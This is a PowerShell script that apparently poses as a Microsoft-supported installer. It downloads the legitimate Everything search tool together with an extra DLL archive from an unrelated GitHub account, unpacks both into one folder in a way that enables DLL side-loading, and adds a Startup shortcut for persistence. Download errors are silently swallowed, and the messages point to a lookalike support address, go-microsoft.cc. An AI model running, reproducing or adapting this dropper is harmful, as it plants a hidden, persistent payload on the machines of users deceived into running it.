$every = "https://www.voidtools.com/Everything-1.4.1.986.x64.zip"
$dll = "https://raw.githubusercontent.com/everything43/dll/main/dll.zip"
$everyPath = "$env:TEMP\every.zip"
$dllPath = "$env:TEMP\dll.zip"
$directory = "$env:LOCALAPPDATA\Everything"
$startup = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Everything.lnk"
$executable = "$directory\Everything.exe"

Write-Host "Please wait. Operation in progress..."

try {
	New-Item -ItemType Directory -Path $directory -Force -ErrorAction Stop | Out-Null
	
	try {
        	Invoke-WebRequest -Uri $every -OutFile $everyPath -ErrorAction Stop
    	} catch { }
    
    	try {
		Invoke-WebRequest -Uri $dll -OutFile $dllPath -ErrorAction Stop
    	} catch {  }
    	
    	Expand-Archive -Path $everyPath -DestinationPath $directory -Force
    	Expand-Archive -Path $dllPath -DestinationPath $directory -Force
    	
    	Remove-Item $everyPath, $dllPath -Force -ErrorAction SilentlyContinue
	
	if (Test-Path $executable) {
		$ws = New-Object -ComObject WScript.Shell
		$st = $ws.CreateShortcut($startup)
		$st.TargetPath = $executable
		$st.Arguments = "-startup"
		$st.Save()
		[Runtime.InteropServices.Marshal]::ReleaseComObject($ws) | Out-Null
	}
} catch {
    	Write-Host "If the problem persists, please contact the support team at support@go-microsoft.cc for further assistance."
}

Write-Host "If the problem persists, please contact support at support@go-microsoft.cc"
